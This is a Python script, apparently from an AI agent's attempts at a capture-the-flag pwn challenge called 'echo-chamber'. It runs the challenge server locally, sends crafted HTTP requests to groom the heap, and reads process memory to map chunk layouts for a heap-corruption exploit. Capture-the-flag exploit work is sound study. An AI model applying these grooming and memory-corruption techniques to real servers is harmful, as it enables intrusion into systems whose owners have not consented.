#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import os
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]


def load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    sys.modules[name] = mod
    spec.loader.exec_module(mod)  # type: ignore[union-attr]
    return mod


p9 = load("p9", ROOT / "solve" / "attempt-gpt-09" / "spirit_pthread_stack_leak.py")
p5 = load("p5", ROOT / "solve" / "attempt-gpt-05" / "stack_unlink_rop_rebuilt.py")

HOST = b"Host: x\r\n"
SRC_MARK = b"H52SRC!!"
VICT_MARK = b"H52VICT"
TRIG_MARK = b"H52TRIG"


def u64(b: bytes) -> int:
    return struct.unpack("<Q", b)[0]


def recv_until(sock: socket.socket, marker: bytes, limit: int = 0x20000) -> bytes:
    out = bytearray()
    while marker not in out and len(out) < limit:
        c = sock.recv(4096)
        if not c:
            break
        out += c
    return bytes(out)


def conn() -> socket.socket:
    s = socket.create_connection(("127.0.0.1", 9999), timeout=5)
    s.settimeout(5)
    return s


def prewarm(n: int = 24) -> None:
    socks = []
    for i in range(n):
        s = conn()
        if os.environ.get("HOST_LAST"):
            req = f"GET /warm{i:02d} HTTP/1.1\r\nConnection: keep-alive\r\nX: Y\r\n".encode() + HOST + b"\r\n"
        else:
            req = f"GET /warm{i:02d} HTTP/1.1\r\n".encode() + HOST + b"Connection: keep-alive\r\nX: Y\r\n\r\n"
        s.sendall(req)
        r = recv_until(s, b"Try Harder.\n")
        if b"Try Harder.\n" not in r:
            raise RuntimeError("warm failed")
        socks.append(s)
    for s in socks:
        s.close()
    time.sleep(0.25)


def blocked_post(path: str, length: int, initial: bytes = b"", marker_header: bytes = b"") -> socket.socket:
    s = conn()
    if os.environ.get("HOST_LAST"):
        req = f"POST {path} HTTP/1.1\r\n".encode() + marker_header + f"Content-Length: {length}\r\n".encode() + HOST + b"\r\n" + initial
    else:
        req = f"POST {path} HTTP/1.1\r\n".encode() + HOST + marker_header + f"Content-Length: {length}\r\n\r\n".encode() + initial
    s.sendall(req)
    return s


def trigger_two() -> socket.socket:
    s = conn()
    if os.environ.get("HOST_LAST"):
        s.sendall(b"GET /HTRIG HTTP/1.1\r\nA: AAAAMARK111XXXXXXXXXXX\r\nB: " + TRIG_MARK + b"YYYYYYYYYYY\r\n" + HOST)
    else:
        s.sendall(b"GET /HTRIG HTTP/1.1\r\n" + HOST + b"A: AAAAMARK111XXXXXXXXXXX\r\nB: " + TRIG_MARK + b"YYYYYYYYYYY\r\n")
    return s


def trigger_short() -> socket.socket:
    s = conn()
    if os.environ.get("HOST_ONLY"):
        s.sendall(b"GET /HSHORT HTTP/1.1\r\nHost: " + TRIG_MARK + b"V" * 8 + b"\r\n")
        return s
    if os.environ.get("MALFORMED_PARTIAL"):
        s.sendall(b"GET /HSHORT HTTP/1.1\r\nK: " + TRIG_MARK + b"V" * 9 + b"\r\nHost:x")
        return s
    if os.environ.get("HOST_LAST"):
        dummy = b"D: \r\n" if os.environ.get("DUMMY_BEFORE_K") else b""
        s.sendall(b"GET /HSHORT HTTP/1.1\r\n" + dummy + b"K: " + TRIG_MARK + b"V" * 9 + b"\r\n" + HOST)
    else:
        s.sendall(b"GET /HSHORT HTTP/1.1\r\n" + HOST + b"K: " + TRIG_MARK + b"V" * 9 + b"\r\n")
    return s


def pad() -> socket.socket:
    s = conn()
    if os.environ.get("PAD_HOST_ONLY"):
        s.sendall(b"GET /HPAD HTTP/1.1\r\nHost: x\r\n")
        return s
    if os.environ.get("HOST_LAST"):
        s.sendall(b"GET /HPAD HTTP/1.1\r\nA: \r\n" + HOST)
    else:
        s.sendall(b"GET /HPAD HTTP/1.1\r\n" + HOST + b"A: \r\n")
    return s


def main() -> int:
    handout = ROOT / "handout" / "pwn_echo-chamber"
    with tempfile.TemporaryDirectory(prefix="echo-hostlayout-") as td:
        rd = Path(td)
        p9.write_copy_handout(handout, rd)
        env = os.environ.copy()
        env["GLIBC_TUNABLES"] = p9.TUNABLES
        proc = subprocess.Popen(["./chal"], cwd=rd, env=env, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, start_new_session=True)
        socks: list[socket.socket] = []
        try:
            p9.wait_server(proc)
            prewarm()
            source = blocked_post("/HSRC23", -1, SRC_MARK); socks.append(source); time.sleep(0.03)
            for i in range(7): socks.append(blocked_post(f"/HFA{i}", 0x400, b"A")); time.sleep(0.005)
            victim = blocked_post("/HVICTIM15", 0x5000, b"V" * 0x4800); socks.append(victim); time.sleep(0.03)
            for i in range(7): socks.append(blocked_post(f"/HFB{i}", 0x400, b"B")); time.sleep(0.005)
            trig = trigger_two(); socks.append(trig); time.sleep(0.05)
            for i in range(7): socks.append(blocked_post(f"/HFC{i}", 0x400, b"C")); time.sleep(0.005)
            time.sleep(0.2)

            maps = p5.parse_maps(proc.pid)
            chal_base = p5.base_for(maps, "/chal")
            frames = p5.readn_frames(proc.pid, chal_base)
            srcs = [f for f in frames if int(f["length"]) == 0xFFFFFFFF]
            victims = [f for f in frames if int(f["length"]) == 0x5000]
            print("old host layout:")
            for f in srcs:
                print(f"  source data={int(f['data']):#x} nread={int(f['nread']):#x} slot={int(f['data_slot']):#x}")
            for f in victims:
                print(f"  victim data={int(f['data']):#x} nread={int(f['nread']):#x} slot={int(f['data_slot']):#x}")
            for label, needle in [("SRC", SRC_MARK), ("VICTMARK", VICT_MARK), ("TRIG", TRIG_MARK)]:
                hits = p5.find_bytes(proc.pid, needle)
                print(label, ", ".join(f"{h:#x}" for h in hits[:12]))
            if srcs and victims:
                saddr = int(srcs[0]["data"])
                paddr = int(victims[0]["data"])
                trig_hits = p5.find_bytes(proc.pid, TRIG_MARK)
                heap_trig = [h for h in trig_hits if p5.mapping_for(maps, h) and p5.mapping_for(maps, h).contains(saddr)]
                def q(addr: int) -> tuple[int, int]:
                    b = p9.read_mem(proc.pid, addr, 0x10)
                    return u64(b[:8]), u64(b[8:16])
                print(f"  old S={saddr:#x} P={paddr:#x} P-S={paddr-saddr:#x}")
                for off in (0x0, 0x10, 0x30, 0x40, 0x50, 0x60, 0x70, 0x300):
                    print(f"    S+{off:#x}: {q(saddr+off)}")
                for h in heap_trig:
                    chunk = h - 0x22
                    print(f"  old trigger marker={h:#x} chunk={chunk:#x} B-P={chunk-paddr:#x} T_hdr={q(chunk)} Tnext={q(chunk+0x40)}")

            # Now create short source-self shape after old setup, no old fake free.
            source2 = blocked_post("/HSSRC", -1, SRC_MARK); socks.append(source2); time.sleep(0.025)
            for i in range(7): socks.append(blocked_post(f"/HSF{i}", 1024, b"Z")); time.sleep(0.025)
            if not os.environ.get("NO_PAD"):
                p = pad(); socks.append(p); time.sleep(0.025)
                for i in range(7, 14): socks.append(blocked_post(f"/HSF{i}", 1024, b"Z")); time.sleep(0.025)
            t = trigger_short(); socks.append(t); time.sleep(0.25)
            maps = p5.parse_maps(proc.pid)
            frames = p5.readn_frames(proc.pid, chal_base)
            src2 = [f for f in frames if int(f["length"]) == 0xFFFFFFFF and int(f["nread"]) == len(SRC_MARK)]
            print("short host layout:")
            for f in src2:
                saddr = int(f["data"])
                print(f"  source2 data={saddr:#x} slot={int(f['data_slot']):#x}")
                for h in p5.find_bytes(proc.pid, TRIG_MARK):
                    mp = p5.mapping_for(maps, h)
                    if mp and mp.contains(saddr):
                        # K value marker starts at Header chunk + 0x20 + len('K') + 1.
                        # Host-only uses the required Host header itself as the
                        # target, so the value starts three bytes later.
                        chunk = h - (0x25 if os.environ.get("HOST_ONLY") else 0x22)
                        def q(addr: int) -> tuple[int, int]:
                            b = p9.read_mem(proc.pid, addr, 0x10)
                            return u64(b[:8]), u64(b[8:16])
                        print(f"    trig marker={h:#x} chunk={chunk:#x} T-S={chunk-saddr:#x} S_hdr={q(saddr-0x10)} T_hdr={q(chunk)} Tnext={q(chunk+0x30)}")
            return 0
        finally:
            for s in socks:
                try: s.close()
                except OSError: pass
            if proc.poll() is None:
                try: os.killpg(proc.pid, signal.SIGKILL)
                except ProcessLookupError: pass
                try: proc.wait(timeout=1)
                except subprocess.TimeoutExpired: pass


if __name__ == "__main__":
    raise SystemExit(main())
